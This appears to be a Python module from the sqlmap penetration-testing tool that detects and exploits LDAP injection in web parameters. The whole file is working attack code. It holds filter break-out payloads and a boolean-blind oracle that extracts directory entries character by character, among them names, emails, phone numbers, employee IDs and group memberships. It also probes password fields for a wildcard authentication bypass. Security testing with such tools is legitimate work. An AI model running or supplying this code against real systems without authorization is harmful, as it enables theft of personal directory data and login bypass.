#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from collections import namedtuple

from lib.core.common import beep
from lib.core.common import randomStr
from lib.core.common import removeReflectiveValues
from lib.core.common import urldecode
from lib.core.common import urlencode
from lib.core.compat import RecursionError
from lib.core.convert import getUnicode
from lib.core.data import conf
from lib.core.data import logger
from lib.core.enums import CUSTOM_LOGGING
from lib.core.enums import PLACE
from lib.utils.nonsql import InconclusiveError
from lib.utils.nonsql import INCONCLUSIVE_MARK
from lib.utils.nonsql import userDecision
from lib.utils.nonsql import resolveBit
from lib.utils.nonsql import stripReflection
from lib.utils.nonsql import sqlErrorPresent
from lib.utils.nonsql import blockedStatus
from lib.utils.nonsql import evaluated
from lib.utils.nonsql import customPostOriginalValue
from lib.utils.nonsql import customPostPayload
from lib.utils.nonsql import ratio as _ratio
from lib.utils.nonsql import userOracleActive
from lib.utils.nonsql import skipParameter
from lib.core.settings import LDAP_CHAR_MAX
from lib.core.settings import LDAP_CHAR_MIN
from lib.core.settings import LDAP_ERROR_REGEX
from lib.core.settings import LDAP_ERROR_SIGNATURES
from lib.core.settings import LDAP_FINGERPRINT_ATTRIBUTES
from lib.core.settings import LDAP_MAX_LENGTH
from lib.core.settings import LDAP_MAX_RECORDS
from lib.core.settings import REFLECTED_VALUE_MARKER
from lib.core.settings import UPPER_RATIO_BOUND
from lib.request.connect import Connect as Request
from lib.utils.xrange import xrange
from lib.utils.nonsql import quote as _quote


SENTINEL = randomStr(length=10, lowercase=True)


# _send() below currently knows how to rebuild GET and POST-style parameter
# strings. Cookie and URI delivery require separate per-place logic and should not
# be advertised until implemented.
LDAP_PLACES = (PLACE.GET, PLACE.POST, PLACE.CUSTOM_POST)

# Breakouts are tried against the original application filter template. The
# generated assertion fragments intentionally stay open-ended: the vulnerable
# application usually appends the closing ')' or trailing substring '*') itself.
LDAP_BREAKOUT_PREFIXES = (
    "*)",       # substring + one assertion:  (attr=*<input>*)
    ")",        # exact-match one assertion:   (attr=<input>)
    "|",        # injection at filter-list head
    "*))(",     # substring + two assertions deep
    "*)))",     # substring + three assertions deep
    ")))",      # exact-match three assertions deep
)

LDAP_TAUTOLOGY_ATTRIBUTES = (
    "objectClass",
    "uid",
    "cn",
)

ENTRY_KEY_ATTRIBUTES = (
    "uid",
    "sAMAccountName",
    "userPrincipalName",
    "mail",
    "cn",
)

DUMP_ATTRIBUTES = (
    "uid",
    "cn",
    "sn",
    "givenName",
    "displayName",
    "mail",
    "sAMAccountName",
    "userPrincipalName",
    "title",
    "department",
    "company",
    "o",
    "ou",
    "telephoneNumber",
    "mobile",
    "manager",
    "description",
    "l",
    "st",
    "street",
    "postalCode",
    "c",
    "co",
    "employeeID",
    "employeeNumber",
    "employeeType",
    "objectClass",
    "objectCategory",
)

MULTI_VALUE_ATTRIBUTES = (
    "member",
    "memberOf",
    "uniqueMember",
)

Slot = namedtuple("Slot", ("place", "parameter", "backend", "oracle", "template", "payload", "breakout", "bypass"))
Slot.__new__.__defaults__ = (None, None, None, None, None, None, None, None)




def _delim(place):
    return (conf.cookieDel or ';') if place == PLACE.COOKIE else (conf.paramDel or '&')


def _confParameters(place):
    try:
        return conf.parameters.get(place, "")
    except AttributeError:
        return conf.parameters[place] if place in conf.parameters else ""


def _originalValue(place, parameter):
    if place == PLACE.CUSTOM_POST:
        return customPostOriginalValue(place, parameter)
    for segment in _confParameters(place).split(_delim(place)):
        name, _, value = segment.partition('=')
        if name.strip() == parameter:
            return urldecode(value, convall=True)       # Note: encoded (back) in _send()
    return conf.paramDict.get(place, {}).get(parameter) or ""


def _replaceSegment(place, parameter, value):
    delimiter = _delim(place)
    raw = _confParameters(place)
    retVal, replaced = [], False

    for part in raw.split(delimiter):
        name, _, _ = part.partition('=')
        if not replaced and name.strip() == parameter:
            retVal.append("%s=%s" % (name, value))
            replaced = True
        else:
            retVal.append(part)

    if not replaced:
        retVal = []
        for name, oldValue in conf.paramDict.get(place, {}).items():
            retVal.append("%s=%s" % (name, value if name == parameter else oldValue))

    return delimiter.join(retVal)


def _send(place, parameter, value):
    skipUrlEncode = conf.skipUrlEncode
    conf.skipUrlEncode = True

    try:
        kwargs = {"raise404": False, "silent": True}
        if place == PLACE.CUSTOM_POST:
            payload = customPostPayload(place, parameter, value)
            if payload is None:
                return None
            kwargs["post"] = payload
        else:
            payload = _replaceSegment(place, parameter, _quote(value, safe=""))
            if place == PLACE.GET:
                # Note: GET parameters are kept decoded (e.g. 'cn=John Smith'), while a raw space makes the request line invalid
                kwargs["get"] = urlencode(payload, safe="%%&=-_%s" % (conf.paramDel or ""), limit=True)
            else:
                kwargs["post"] = payload

        if conf.verbose >= 3:
            logger.log(CUSTOM_LOGGING.PAYLOAD, payload)
        page, _, code = Request.getPage(**kwargs)
        # a transport failure or a BLOCKED/ERROR status (5xx, 403/429 WAF/rate-limit) is not a usable
        # oracle sample - signal None so `_boolean`/`extract` (which reject None) can't decide on it
        if blockedStatus(code):
            return None
        # Strip the payload back out before anything compares pages. An endpoint that merely ECHOES the
        # parameter differs between any two probes because the payloads differ, which satisfies a
        # true/false differential without a single expression being evaluated - that reported plain
        # reflective search pages as injectable. On a blind target the payload is not in the page, so
        # this is a no-op.
        # Two layers on purpose: sqlmap's scan-wide heuristic (which can switch itself off) AND a plain
        # deterministic strip that cannot. See stripReflection().
        return stripReflection(removeReflectiveValues(page, value, suppressWarning=True), value) or ""
    except Exception as ex:
        logger.debug("LDAP probe request failed: %s" % getUnicode(ex))
        return None
    finally:
        conf.skipUrlEncode = skipUrlEncode


def _isError(page):
    # an LDAP error body OR a recognized SQL/DBMS error marks a response as NOT a valid boolean
    # template. The SQL/DBMS check (reusing sqlmap's errors.xml via htmlParser + the generic
    # `SQL (warning|error|syntax)` marker) is essential: an LDAP filter break-out like `1)(uid=*`
    # trips a DBMS SYNTAX ERROR on a SQL-injectable parameter, and that error page merely differs
    # from a normal page - which would otherwise fake a boolean oracle and misreport SQLi as LDAP.
    page = getUnicode(page or "")
    return bool(re.search(LDAP_ERROR_REGEX, page)) or sqlErrorPresent(page)


def _backendFromError(page):
    page = getUnicode(page or "")
    for backend, regex in LDAP_ERROR_SIGNATURES:
        if re.search(regex, page):
            return backend
    # ONLY a genuine LDAP error names a (generic) LDAP back-end - never a SQL/DBMS error (which
    # _isError() also flags, so it can reject a faked oracle, but which must NOT be attributed to LDAP)
    return "Generic LDAP" if re.search(LDAP_ERROR_REGEX, page) else None


def _probeBackendByParserError(place, parameter):
    """Probe for LDAP filter parser errors to obtain a backend hint.
    This is NOT authoritative vulnerability detection -- only a boolean
    oracle (from _detectBoolean) confirms exploitable injection."""

    original = _originalValue(place, parameter) or "x"
    normal = _send(place, parameter, original)
    if normal is None:
        return None, None

    # Use LDAP filter syntax breakers, not apostrophes. Apostrophes are not LDAP
    # filter metacharacters and only detect broken LDAP emulators backed by SQL.
    for suffix in (")", "*)"):
        payload = original + suffix
        broken = _send(place, parameter, payload)

        if broken is None or _ratio(normal, broken) >= UPPER_RATIO_BOUND:
            continue

        backend = _backendFromError(broken)
        if backend and not _isError(normal):
            return backend, payload

    return None, None


def _boolean(truthy, falsy):
    """Return the reproducible true page when true/false probes diverge."""

    truePage = truthy()
    if truePage is None or _isError(truePage):
        return None

    falsePage = falsy()
    if falsePage is None or _isError(falsePage):
        return None

    truePage2 = truthy()
    if truePage2 is None or _isError(truePage2) or _ratio(truePage, truePage2) < UPPER_RATIO_BOUND:     # the TRUE side must independently reproduce
        return None
    falsePage2 = falsy()
    if falsePage2 is None or _isError(falsePage2) or _ratio(falsePage, falsePage2) < UPPER_RATIO_BOUND:      # the FALSE side must independently reproduce too
        return None

    # honor an explicit user oracle (--string/--not-string/--regexp) over raw similarity
    if userOracleActive():
        return truePage if (userDecision(truePage) is True and userDecision(falsePage) is False) else None

    if _ratio(truePage, falsePage) < UPPER_RATIO_BOUND:     # ... and true must differ from false
        return truePage

    return None


def _detectBoolean(place, parameter):
    """Return (template, payload, breakout) for boolean-blind LDAPi."""

    original = _originalValue(place, parameter) or ""

    # Note: original value that matches something (i.e. the usual case) keeps both sides of an OR filter true, while a
    # value that does not match anything keeps both sides of an AND filter false. Hence, both need to be used
    candidates = [(breakout, attr, original) for breakout in LDAP_BREAKOUT_PREFIXES for attr in LDAP_TAUTOLOGY_ATTRIBUTES]
    if original:
        candidates.extend((breakout, "cn", SENTINEL) for breakout in LDAP_BREAKOUT_PREFIXES)

    for breakout, attr, lead in candidates:
        # MATCHED controls: true and false share the SAME breakout, the SAME attribute and the
        # SAME open-fragment shape - only the assertion's truth changes. `(attr=*` matches every
        # directory entry; `(attr=<sentinel>` matches none. A diverging pair proves the value is
        # parsed as an LDAP FILTER (the `)(...` escaped the surrounding filter), which a plain
        # string search cannot reproduce. The old false control was a bare `original+SENTINEL`
        # (an UNMATCHED ordinary string), so a validation layer or wildcard search could diverge
        # for reasons unrelated to filter injection - a false positive.
        truePayload = "%s%s(%s=*" % (lead, breakout, attr)
        falsePayload = "%s%s(%s=%s" % (lead, breakout, attr, SENTINEL)
        template = _boolean(lambda p=truePayload: _send(place, parameter, p),
                            lambda p=falsePayload: _send(place, parameter, p))
        # Note: further pair, consisting of the very same characters, so that reaction to the text itself is not taken as an evaluation
        def twin(base=lead + breakout, attr=attr):
            value = randomStr(10, lowercase=True)
            return _send(place, parameter, "%s(!(%s=%s))(objectClass=*" % (base, attr, value)), _send(place, parameter, "%s(!(objectClass=*))(%s=%s" % (base, attr, value))
        if template is not None and evaluated(template, _send(place, parameter, falsePayload) or "", twin, _isError):
            return template, truePayload, breakout

    # NOTE: no bare `*`-vs-sentinel fallback. A wildcard returning more records is normal search
    # behavior, not proof of an LDAP filter-boundary escape, and carries no breakout for extraction.

    return None, None, None


def _isPasswordParam(parameter):
    parameter = getUnicode(parameter or "").lower()
    return any(_ in parameter for _ in ("pass", "pwd", "secret", "pin", "cred", "key", "token", "auth"))


def _detectAuthBypass(place, parameter):
    if not _isPasswordParam(parameter):
        return None

    # Note: one more plain character shows if the page differs anyway (e.g. nonces or a length validation), while
    # both characters are left out everywhere as _send() replaces the (e.g. reflected) value inside its own page only
    def pageFor(value):
        page = _send(place, parameter, value)
        return None if page is None else re.sub(r"%s|[*0]" % REFLECTED_VALUE_MARKER, "", page)

    starPage, plainPage, sentinelPage = (pageFor(_) for _ in ("*", "0", SENTINEL))

    if None not in (starPage, plainPage, sentinelPage) and _ratio(starPage, sentinelPage) < UPPER_RATIO_BOUND <= _ratio(plainPage, sentinelPage):
        return "*"

    return None


def _fingerprintByError(backend):
    if not backend:
        return None
    if "Active Directory" in backend:
        return "Microsoft Active Directory"
    if "OpenLDAP" in backend:
        return "OpenLDAP"
    if "ApacheDS" in backend:
        return "ApacheDS"
    if "Oracle" in backend:
        return "Oracle Directory Server"
    if "389" in backend:
        return "389 Directory Server"
    if "python-ldap" in backend or "Java JNDI" in backend:
        return backend
    return backend


def _ldapLiteral(value):
    """Escape an LDAP assertion value (Note: transport encoding is done in _send())."""

    value = getUnicode(value)
    value = value.replace("\\", "\\5c")
    value = value.replace("*", "\\2a")
    value = value.replace("(", "\\28")
    value = value.replace(")", "\\29")
    value = value.replace("\x00", "\\00")
    return value


class _ProbeBuilder(object):
    """
    Build payloads that preserve the winning breakout shape.

    Simple probes are open fragments, e.g. SENTINEL*)(uid=adm*
    The target application's original filter template supplies the closing suffix.
    Compound probes close their own (&...) filter, then open a dummy assertion to
    consume that same application suffix.
    """

    def __init__(self, breakout, lead=None):
        self.breakout = breakout or ")"
        self.lead = SENTINEL if lead is None else lead

        # Note: dummy assertion must not match in case of an OR filter (lead does not match), while it has to match in case of an AND filter
        # (Note: 'cn' because values of 'objectClass' are validated by some of the clients, e.g. ldap3)
        self.eater = "(cn=%s*" % SENTINEL if lead is None else "(objectClass=*"

    def raw(self, fragment):
        return "%s%s%s" % (self.lead, self.breakout, fragment)

    def presence(self, attr, constraint=None, exclusions=None):
        assertion = "(%s=*)" % attr
        if constraint or exclusions:
            return self._compound(assertion, constraint=constraint, exclusions=exclusions)
        return self.raw("(%s=*" % attr)

    def prefix(self, attr, value, constraint=None, exclusions=None):
        assertion = "(%s=%s*)" % (attr, _ldapLiteral(value))
        if constraint or exclusions:
            return self._compound(assertion, constraint=constraint, exclusions=exclusions)
        return self.raw("(%s=%s*" % (attr, _ldapLiteral(value)))

    def contains(self, attr, value, constraint=None, exclusions=None):
        assertion = "(%s=*%s*)" % (attr, _ldapLiteral(value))
        if constraint or exclusions:
            return self._compound(assertion, constraint=constraint, exclusions=exclusions)
        return self.raw("(%s=*%s*" % (attr, _ldapLiteral(value)))

    def equals(self, attr, value, constraint=None, exclusions=None):
        # Note: only compound probe has the assertion closed on its own (i.e. does not depend on the trailing template)
        return self._compound("(%s=%s)" % (attr, _ldapLiteral(value)), constraint=constraint, exclusions=exclusions)

    def _compound(self, assertion, constraint=None, exclusions=None):
        clauses = []

        if constraint:
            cAttr, cValue = constraint
            clauses.append("(%s=%s)" % (cAttr, _ldapLiteral(cValue)))

        for eAttr, eValue in exclusions or ():
            clauses.append("(!(%s=%s))" % (eAttr, _ldapLiteral(eValue)))

        compound = "(&%s%s)" % ("".join(clauses), assertion)

        # Dummy suffix eater: the original app template can safely append its tail.
        return self.raw("%s%s" % (compound, self.eater))


def _makeOracle(place, parameter, breakout, lead=None):
    """Build the extraction oracle by RECALIBRATING its true/false models on the SAME base + winning
    breakout the extraction payloads use - the `_ProbeBuilder` leads every probe with SENTINEL, so
    the models must too. A matched always-true filter `SENTINEL<breakout>(objectClass=*` (objectClass
    is on every entry) and a matched always-FALSE `SENTINEL<breakout>(cn=<sentinel>` (no entry has
    it). The `lead` is the original value in case of an AND filter. The old oracle compared SENTINEL-
    based extraction payloads against an ORIGINAL-based detection template and a bare unreproduced
    SENTINEL false page - a base/shape mismatch. Reproduce both, require separable, else None."""

    cache = {}

    def request(payload):
        # cache ONLY usable responses - a cached transient failure would freeze a wrong bit forever
        if payload not in cache:
            page = _send(place, parameter, payload)
            if page is not None and not _isError(page):
                cache[payload] = page
            return page
        return cache[payload]

    builder = _ProbeBuilder(breakout, lead)
    truePayload = builder.raw("(objectClass=*")
    falsePayload = builder.raw("(cn=%s" % SENTINEL)
    trueModel = request(truePayload)
    falseModel = request(falsePayload)

    if trueModel is None or falseModel is None or _isError(trueModel) or _isError(falseModel):
        return None
    trueAgain = _send(place, parameter, truePayload)
    if trueAgain is None or _isError(trueAgain) or _ratio(trueModel, trueAgain) < UPPER_RATIO_BOUND:      # reproduce true
        return None
    falseAgain = _send(place, parameter, falsePayload)
    if falseAgain is None or _isError(falseAgain) or _ratio(falseModel, falseAgain) < UPPER_RATIO_BOUND:    # reproduce false
        return None
    if _ratio(trueModel, falseModel) >= UPPER_RATIO_BOUND:      # not separable -> can't extract reliably
        return None

    def extract(payload):
        # a positive bit (attribute-prefix match) must lean CLEARLY toward the recalibrated TRUE
        # model over the matched FALSE model (shared 3-way classifier) - NOT merely "different from
        # a bare sentinel page", which read a dynamic token / WAF body / transient exception as a
        # match and fabricated LDAP values one character at a time. A transport failure / error is
        # UNKNOWN (routed through resolveBit -> retry -> InconclusiveError), never a pre-decided False.
        page = request(payload)
        usable = page if (page is not None and not _isError(page)) else None

        def fresh():
            p = _send(place, parameter, payload)
            return None if (p is None or _isError(p)) else p
        return resolveBit(usable, trueModel, falseModel, fresh)

    def oracle(payload):
        return extract(payload)

    oracle.extract = extract
    oracle.template = trueModel
    oracle.falsePage = falseModel
    oracle.cache = cache
    oracle.builder = builder
    return oracle


# Avoid LDAP metacharacters in blind character extraction. In real LDAP they can
# be escaped, but many simple test harnesses decode them before wildcard handling,
# The filter metacharacters *, (, ), \ are INCLUDED in the extraction charset: `_ldapLiteral()` escapes
# each one (*->\2a, (->\28, )->\29, \->\5c) in the prefix probe, so they are matched as LITERAL bytes
# (no wildcard / no false positive) and a value like `CN=Smith\, John (Admin)` or `abc*def` is recovered
# in full instead of being truncated at the first metacharacter. They sit at the FREQUENCY TAIL (rare in
# real data), so common characters are still tried first.
_META_ORDS = set()
_FREQ = (tuple(xrange(ord('a'), ord('z') + 1)) +
         tuple(xrange(ord('A'), ord('Z') + 1)) +
         tuple(xrange(ord('0'), ord('9') + 1)) +
         tuple(ord(_) for _ in "@._-+ ") +
         tuple(ord(_) for _ in "*()\\"))            # filter metacharacters (escaped by _ldapLiteral)
_CHARSET = []
for _ in _FREQ:
    if LDAP_CHAR_MIN <= _ <= LDAP_CHAR_MAX and _ not in _META_ORDS and _ not in _CHARSET:
        _CHARSET.append(_)
for _ in xrange(LDAP_CHAR_MIN, LDAP_CHAR_MAX + 1):
    if _ not in _META_ORDS and _ not in _CHARSET:
        _CHARSET.append(_)


def _exists(oracle, builder, attr, constraint=None, exclusions=None):
    try:
        return oracle.extract(builder.presence(attr, constraint=constraint, exclusions=exclusions))
    except InconclusiveError:
        return False                                    # existence unknown -> skip this attribute


def _inferAttribute(oracle, builder, attr, constraint=None, exclusions=None, maxLen=LDAP_MAX_LENGTH, strict=False):
    value = ""
    probes = 0

    try:
        for _ in xrange(maxLen):
            found = False

            for cp in _CHARSET:
                candidate = value + chr(cp)
                probes += 1

                if oracle.extract(builder.prefix(attr, candidate, constraint=constraint, exclusions=exclusions)):
                    value = candidate
                    found = True
                    break

            if not found:
                break

            # Three or more consecutive trailing spaces never occur in real
            # directory data.  When the server-side LDAP-to-SQL translation
            # (or equivalent) spuriously matches a trailing-space probe (e.g.
            # mail=user@dom * matching user@dom), the extraction would
            # otherwise chase an endless phantom suffix.  Terminate and strip.
            if value.endswith("   "):
                value = value.rstrip()
                break

        # Note: end of the value or a character that can't be recovered (e.g. non-ASCII)
        if value and len(value) < maxLen and not oracle.extract(builder.equals(attr, value, constraint=constraint, exclusions=exclusions)):
            logger.warning("value of attribute '%s' is truncated because of an unsupported character after '%s'" % (attr, value))
            if not strict:
                value += "?"
    except InconclusiveError:
        # a structural caller (entry-key enumeration) must SEE the abort to mark the dump partial - it
        # is NOT end-of-data; a per-value caller instead gets None and renders an inconclusive marker
        if strict:
            raise
        logger.warning("LDAP extraction aborted for attribute '%s' (responses still inconclusive after retries)" % attr)
        return None

    logger.debug("LDAP blind inference: %d probes for attribute '%s' (length=%d)" % (probes, attr, len(value)))
    return value


def _fingerprintByAttribute(oracle, builder):
    for attr, expected, backend in LDAP_FINGERPRINT_ATTRIBUTES:
        if not _exists(oracle, builder, attr):
            continue

        try:
            if not expected or oracle.extract(builder.contains(attr, expected)):
                return backend
        except InconclusiveError:
            pass

    return None


def _dumpInband(oracle, slot):
    """If the always-true template page exposes directory entries directly
    (e.g. as JSON), extract them in one shot instead of blind brute-force."""
    import json

    page = oracle.template
    if not page or not page.strip().startswith('{'):
        return False

    try:
        data = json.loads(page)
        entries = data.get("entries") or data.get("results") or ()
    except (ValueError, TypeError, RecursionError):
        return False

    if not entries or not isinstance(entries, (list, tuple)):
        return False

    columns = []
    seen = set()
    for entry in entries:
        if not isinstance(entry, dict):
            continue
        for key in entry:
            if key not in seen:
                columns.append(getUnicode(key))
                seen.add(key)

    if not columns:
        return False

    rows = []
    for entry in entries:
        if not isinstance(entry, dict):
            continue
        rows.append(tuple(getUnicode(entry.get(c, "")) for c in columns))

    # Drop columns where every row is empty (common with wide schemas).
    populated = []
    for ci, col in enumerate(columns):
        if any(r[ci] for r in rows):
            populated.append(ci)
    if populated and len(populated) < len(columns):
        columns = [columns[i] for i in populated]
        rows = [tuple(r[i] for i in populated) for r in rows]

    logger.info("in-band data exposure: %d record(s)" % len(rows))
    _dumpTable("LDAP: %s parameter '%s' in-band entries" % (slot.place, slot.parameter),
               columns, rows)
    return True


def _probeRootDSE(oracle, builder):
    for attr in ("namingContexts", "subschemaSubentry", "vendorName", "vendorVersion"):
        if not _exists(oracle, builder, attr):
            continue

        value = _inferAttribute(oracle, builder, attr)
        if value:
            logger.info("directory %s: '%s'" % (attr, value))


def _enumerateEntryKeys(oracle, builder):
    for keyAttr in ENTRY_KEY_ATTRIBUTES:
        if not _exists(oracle, builder, keyAttr):
            continue

        values, partial = [], False
        while len(values) < LDAP_MAX_RECORDS:
            exclusions = [(keyAttr, _) for _ in values]
            try:
                # strict: an inconclusive NEXT-entry key probe is UNKNOWN, not the end of the directory
                value = _inferAttribute(oracle, builder, keyAttr, exclusions=exclusions, strict=True)
            except InconclusiveError:
                partial = True
                logger.warning("directory entry enumeration became inconclusive after %d entr%s, so the dump is partial" % (len(values), "y" if len(values) == 1 else "ies"))
                break

            if not value:                               # genuine end
                break

            if value in values:                         # truncated value could not be excluded
                partial = True
                logger.warning("unable to skip the already identified directory entry %s='%s', so the dump is partial" % (keyAttr, value))
                break

            values.append(value)
            logger.info("identified directory entry: %s='%s'" % (keyAttr, value))

        if values:
            if len(values) >= LDAP_MAX_RECORDS:
                logger.warning("directory enumeration reached the limit of %d records, some entries might be omitted" % LDAP_MAX_RECORDS)
                partial = True                          # a truncated cap is NOT a complete dump
            return keyAttr, values, partial

    return None, [], False


def _dumpEntries(oracle, builder, place, parameter):
    keyAttr, keys, partial = _enumerateEntryKeys(oracle, builder)
    if not keys:
        logger.warning("could not identify a stable directory entry key")
        return False

    rows = []
    discovered = set()

    for key in keys:
        constraint = (keyAttr, key)
        row = {keyAttr: key}
        logger.info("extracting attributes for entry %s='%s'" % (keyAttr, key))

        for attr in DUMP_ATTRIBUTES:
            if attr == keyAttr:
                continue

            logger.info("probing attribute '%s'" % attr)
            if not _exists(oracle, builder, attr, constraint=constraint):
                continue
            # an attribute confirmed to exist but whose value is inconclusive must show the marker, NOT
            # be silently omitted (which would read as "attribute absent")
            value = _inferAttribute(oracle, builder, attr, constraint=constraint)
            row[attr] = INCONCLUSIVE_MARK if value is None else value
            discovered.add(attr)

        rows.append(row)

    columns = [keyAttr] + [_ for _ in DUMP_ATTRIBUTES if _ != keyAttr and _ in discovered]
    tableRows = [tuple(row.get(column, "") for column in columns) for row in rows]

    completeness = " (partial, entry enumeration aborted due to inconclusive responses)" if partial else ""
    logger.info("dumped %d entr%s%s" % (len(rows), "y" if len(rows) == 1 else "ies", completeness))
    _dumpTable("LDAP: %s parameter '%s' directory entries%s" % (place, parameter, completeness), columns, tableRows)
    return True


def _dumpMultiValues(oracle, builder, place, parameter):
    dumped = False

    for attr in MULTI_VALUE_ATTRIBUTES:
        if not _exists(oracle, builder, attr):
            continue

        # Multi-valued attributes (member, memberOf, uniqueMember) can hold several values in ONE entry.
        # LDAP filters are ENTRY-scoped, so the intuitive "exclude each recovered value to get the next"
        # walk is WRONG: (!(member=A)) excludes the whole ENTRY that holds member=A, so a second value of
        # the SAME entry can never surface, and the probe may instead match a DIFFERENT entry that also
        # carries the attribute - silently mixing entries while claiming a complete multi-value dump.
        # Recovering one value per attribute and labelling it honestly is correct; true per-value
        # enumeration needs a unique-entry binding or AD ranged retrieval (member;range=0-*), not
        # negation. Report the single recovered value as exactly that.
        value = _inferAttribute(oracle, builder, attr)
        if value:
            logger.info("recovered one matching value of multi-valued attribute '%s' "
                        "(other values cannot be reliably enumerated)" % attr)
            _dumpTable("LDAP: %s parameter '%s' '%s' (one matching value, other values not enumerated)" % (place, parameter, attr),
                       [attr], [(value,)])
            dumped = True

    return dumped


def _grid(columns, rows):
    columns = [getUnicode(_) for _ in columns]
    rows = [[getUnicode(_) for _ in row] for row in rows]

    widths = []
    for index, column in enumerate(columns):
        width = len(column)
        for row in rows:
            if index < len(row):
                width = max(width, len(row[index]))
        widths.append(width)

    separator = "+-" + "-+-".join("-" * _ for _ in widths) + "-+"

    def line(cells):
        return "| " + " | ".join((cells[index] if index < len(cells) else "").ljust(widths[index]) for index in xrange(len(columns))) + " |"

    return "\n".join([separator, line(columns), separator] + [line(row) for row in rows] + [separator])


def _dumpTable(title, columns, rows):
    if rows:
        conf.dumper.singleString("%s:\n%s" % (title, _grid(columns, rows)))


def ldapScan():
    global SENTINEL
    SENTINEL = randomStr(length=10, lowercase=True)

    debugMsg = "'--ldap' is self-contained: it detects LDAP injection in HTTP "
    debugMsg += "parameters and dumps reachable directory entries. SQL enumeration "
    debugMsg += "switches (--banner, --dbs, --tables, --users, --sql-query) are ignored"
    logger.debug(debugMsg)

    if not conf.paramDict:
        logger.error("no parameter(s) found for testing (e.g. provide GET parameters or option '--data')")
        return

    tested = found = 0
    slots = []

    for place in (_ for _ in LDAP_PLACES if _ in conf.paramDict):
        for parameter in list(conf.paramDict[place].keys()):
            if skipParameter(place, parameter):
                continue

            tested += 1
            logger.info("testing LDAP injection on %s parameter '%s'" % (place, parameter))

            # Phase 1: probe the LDAP filter parser for a backend hint.
            # This is NOT authoritative -- only a boolean oracle confirms
            # exploitable injection.
            backendHint, _errorPayload = _probeBackendByParserError(place, parameter)
            if backendHint:
                backendHint = _fingerprintByError(backendHint)

            # Phase 2: establish a boolean oracle (authoritative).
            template, payload, breakout = _detectBoolean(place, parameter)
            if template is not None and breakout:
                found += 1
                backend = backendHint or None
                if conf.beep:
                    beep()

                oracle = _makeOracle(place, parameter, breakout) or _makeOracle(place, parameter, breakout, _originalValue(place, parameter) or "")
                if oracle is None:
                    # detection confirmed, but the extraction true/false models are not reliably
                    # separable -> report the finding WITHOUT dumping (never fabricate directory data)
                    logger.info("%s parameter '%s' is vulnerable to LDAP injection (back-end: '%s'), but "
                                "data extraction is disabled (true and false responses are not reliably distinguishable)" % (place, parameter, backend or "Generic"))
                    conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: LDAP injection\n    Title: LDAP boolean-based blind (extraction unavailable)\n    Payload: %s\n---" % (parameter, place, payload))
                    continue
                logger.info("%s parameter '%s' is vulnerable to LDAP injection (back-end: '%s')" % (place, parameter, backend or "Generic"))
                slots.append(Slot(place=place, parameter=parameter, backend=backend, oracle=oracle, template=oracle.template, payload=payload, breakout=breakout))
                continue

            # Phase 3: wildcard behavior on a credential field. A `*`-vs-random response difference is
            # NOT a confirmed authentication bypass: it proves neither a query-boundary escape nor an
            # authenticated-state transition (no redirect / session cookie / success-marker check here).
            # Report it as INFORMATIONAL only - a confirmed bypass needs a real authenticated-state proof.
            bypass = _detectAuthBypass(place, parameter)
            if bypass:
                logger.info("%s parameter '%s': wildcard '*' changes the response (possible LDAP injection, not confirmed)" % (place, parameter))
                continue

            # Parser-error alone is not exploitable -- log it but do not
            # create a vulnerability report.
            if backendHint:
                logger.info("%s parameter '%s' reaches an LDAP filter parser (back-end: '%s'), but no exploitable boolean-based blind injection could be established" % (place, parameter, backendHint))

    if not slots:
        if found:
            logger.info("LDAP scan complete")
            return
        if tested:
            warnMsg = "no parameter appears to be injectable via LDAP injection (%d tested)" % tested
        else:
            warnMsg = "no parameters found to test for LDAP injection"
        logger.warning(warnMsg)
        return

    # Print auth-bypass reports.
    for slot in slots:
        if slot.bypass:
            conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: LDAP injection\n    Title: LDAP auth bypass (wildcard)\n    Payload: %s=%s\n---" % (slot.parameter, slot.place, slot.parameter, slot.bypass))

    # Select the first oracle-bearing slot for fingerprint + enumeration.
    slot = next((_ for _ in slots if _.oracle and _.breakout), None)
    if not slot:
        logger.info("LDAP scan complete")
        return

    # Refine backend fingerprint if we only have a generic hint.
    oracle = slot.oracle
    builder = oracle.builder
    if not slot.backend or slot.backend == "Generic LDAP":
        backend = _fingerprintByAttribute(oracle, builder)
        if backend:
            logger.info("identified back-end: '%s'" % backend)
            slot = slot._replace(backend=backend)

    # Determine extraction method: in-band if the template page already
    # contains parseable JSON entries, otherwise blind.
    import json
    page = oracle.template
    inband = False
    if page and page.strip().startswith('{'):
        try:
            data = json.loads(page)
            entries = data.get("entries") or data.get("results") or ()
            inband = bool(entries and isinstance(entries, (list, tuple)))
        except (ValueError, TypeError, RecursionError):
            pass

    title = "LDAP in-band data exposure" if inband else "LDAP boolean-based blind"
    conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: LDAP injection\n    Title: %s\n    Payload: %s=%s\n---" % (slot.parameter, slot.place, title, slot.parameter, slot.payload))

    logger.info("probing RootDSE-style directory metadata")
    _probeRootDSE(oracle, builder)

    if inband:
        dumped = _dumpInband(oracle, slot)
    else:
        dumped = _dumpEntries(oracle, builder, slot.place, slot.parameter)
        dumped = _dumpMultiValues(oracle, builder, slot.place, slot.parameter) or dumped

    if not dumped:
        warnMsg = "LDAP injection is confirmed, but no directory data could be extracted. "
        warnMsg += "The injection point might allow only limited inference, or access controls (ACLs) might restrict reads"
        logger.warning(warnMsg)

    logger.info("LDAP scan complete")
